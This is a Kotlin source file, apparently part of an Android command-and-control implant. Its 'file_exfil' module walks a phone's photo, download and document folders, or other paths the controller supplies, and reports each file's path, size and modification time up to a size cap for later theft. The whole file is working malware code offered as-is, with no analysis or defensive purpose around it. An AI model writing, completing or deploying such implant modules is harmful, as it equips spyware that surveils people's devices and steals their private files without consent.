package com.c2.implant.modules

import android.content.Context
import com.c2.implant.core.J
import kotlinx.serialization.json.JsonElement
import kotlinx.serialization.json.JsonObject
import java.io.File

class FileExfilModule : Module {
    override val name = "file_exfil"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        val maxMb = J.long(args, "max_mb") ?: 100L
        val maxBytes = maxMb * 1024L * 1024L
        val paths = J.arr(args, "paths")?.mapNotNull { J.str(it, "path") }
            ?: listOf("/sdcard/DCIM", "/sdcard/Download", "/sdcard/Documents")

        val files = mutableListOf<JsonElement>()
        var total = 0L
        outer@ for (p in paths) {
            val root = File(p)
            if (!root.exists()) continue
            val stack = ArrayDeque<File>()
            stack.add(root)
            while (stack.isNotEmpty()) {
                val f = stack.removeLast()
                if (f.isDirectory) {
                    val children = try { f.listFiles() } catch (_: Throwable) { null }
                        ?: continue
                    for (c in children) stack.add(c)
                } else if (f.isFile) {
                    val size = try { f.length() } catch (_: Throwable) { 0L }
                    if (total + size > maxBytes) break@outer
                    total += size
                    files.add(J.obj()
                        .put("path", f.absolutePath)
                        .put("size", size)
                        .put("mtime", f.lastModified()).build())
                }
            }
        }
        return J.obj().put("status", "ok")
            .putArray("files", files)
            .put("total_bytes", total).build()
    }
}
